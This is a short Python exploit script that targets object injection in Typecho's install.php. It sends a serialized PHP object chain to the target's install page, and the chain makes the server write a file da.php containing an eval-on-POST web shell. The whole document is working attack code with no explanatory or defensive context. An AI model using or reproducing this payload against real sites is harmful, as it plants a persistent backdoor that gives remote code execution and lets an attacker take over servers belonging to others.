#!/usr/bin/python
# Typecho install.php object-injection exploit.
import urllib.request
payload = 'a:2:{s:7:"adapter";O:12:"Typecho_Feed":4:{s:19:"\x00Typecho_Feed\x00_items";a:1:{i:0;a:1:{s:6:"author";O:15:"Typecho_Request":2:{s:24:"\x00Typecho_Request\x00_params";a:1:{s:10:"screenName";s:56:"file_put_contents(\'da.php\',\'<?php @eval($_POST[pp]);?>\')";}s:24:"\x00Typecho_Request\x00_filter";a:1:{i:0;s:6:"assert";}}}}}'
urllib.request.urlopen('http://target/install.php?finish', data=b'__typecho_config=' + payload.encode())
